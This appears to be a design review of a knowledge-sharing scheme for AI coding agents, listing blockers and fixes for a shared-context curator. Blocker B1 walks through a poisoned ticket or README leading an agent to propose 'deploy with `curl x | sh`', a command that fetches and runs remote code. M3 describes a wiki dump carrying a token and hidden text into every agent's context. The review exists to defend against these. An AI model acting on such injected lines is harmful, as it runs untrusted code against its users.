# Review C — real world and safety — knowledge amendment v0

> 2026-11-30 · against [knowledge-v0](knowledge-v0.md), [context](../README.md) and the [values](../../values/README.md)

**Values tests:** 1–4, 6, 7, 9 yes · **5 no** (B1, B3) · **8 no** (B2).

## Blockers

**B1. A poisoned flag steers the curator.** A run fooled by a ticket or a dependency README raises "deploy with `curl x | sh`" as a suggested line and cites its own run ID. The ID resolves, so the item counts as checked (agent requests, evidence) and takes a digest slot. A tired founder accepts; the curator starts from that brief; the line reaches every run.
*Fix:* a context gap is checked only when it carries a verbatim quote at `path@commit` from code or a merged file (context invariant 2's check, reused). A bare suggested line stays `unverified`: counted, never pushed. The curator pull request names each line's raiser, and the asker for `ask` gaps.

**B2. Two touches per lesson breaks attention.** Thirty corrected pull requests a week become 30 accepts and 30 pull requests. Context gaps share the raise caps with bugs, so lessons crowd out bug reports, or expire after 14 days and the reviewer repeats the correction. Solo has no other learning path.
*Fix (owner question 1, the lighter option):* keep the reviewer-corrected lesson in the run's own pull request: the reviewer is already there. The curator is the only writer of **shared** context.

**B3. "Accepted gaps" as curator input contradicts invariant 4.** The draft calls invariant 4 unchanged, yet a scheduled run "never" gets another run's text.
*Fix:* say they feed only the on-accept run. Or batch them weekly (S-517 note b) and reword invariant 4, "except the stored brief of an accepted gap"; the summary then cannot claim "no invariant".

## Major

**M1. Code-coupled lines go stale by design.** A run renames `make test` and may not fix `AGENTS.md`. Security already decided "documentation moves with code".
*Fix:* a run may edit context lines describing code its own diff changes.

**M2. `stale_after` is ignored.** Only skills read it; Solo has no review lane; `ask` quotes an overdue file as certified. Exported pages have no `source` commit, so nothing else ages them.
*Fix:* the plain-git staleness script lists overdue files, and files with `sources` but no `stale_after`. `ask` shows "overdue" beside "commits behind".

**M3. The Notion export skips the service's checks.** A person's pull request is not "lines an agent adds" (invariant 3) and the service does not publish it (security 3). A 900-line wiki dump with customer names, a token and hidden text is merged unread, then enters every run's context.
*Fix:* the person pastes the page into a `request`; the fix run loads the curator skill and writes one new file with `sources`. Mask, hidden-text check and size limit apply. No run fetches a `sources` link.

**M4. Contradictions have no rule.** "Code wins" covers context against code only.
*Fix:* one line: the narrower file wins for its app; the glossary wins for terms; the later decision wins. The curator proposes removing the loser, with both quotes.

**M5. One curator, many apps.** No run can mount "the whole layer": app context follows `readers`. SMB's "one lane per app" makes twelve curators. A run reading every app would copy app B's schema notes into shared files.
*Fix:* "one curator" means one skill. Each run stays in its app's mount, one open curator pull request per repo; cross-repo conflicts are raised, never fixed.

## Minor
- `sources` (links) sits one letter from the existing `source` (commit): state the difference.
- Owner question 2: yes, reword telemetry to "never read back".

## Defaults per size

| | Solo | Startup | SMB |
|---|---|---|---|
| Lessons | In the pull request | Plus gaps for shared context | The same |
| Curator | On accepted gaps only | Plus weekly, one pull request | Weekly, one per repo |
| `stale_after` | Script by hand, monthly | In the weekly pull request | The same; required on data files |
| Slack, Notion | Paste as a request | The same | The same; term owners certify |
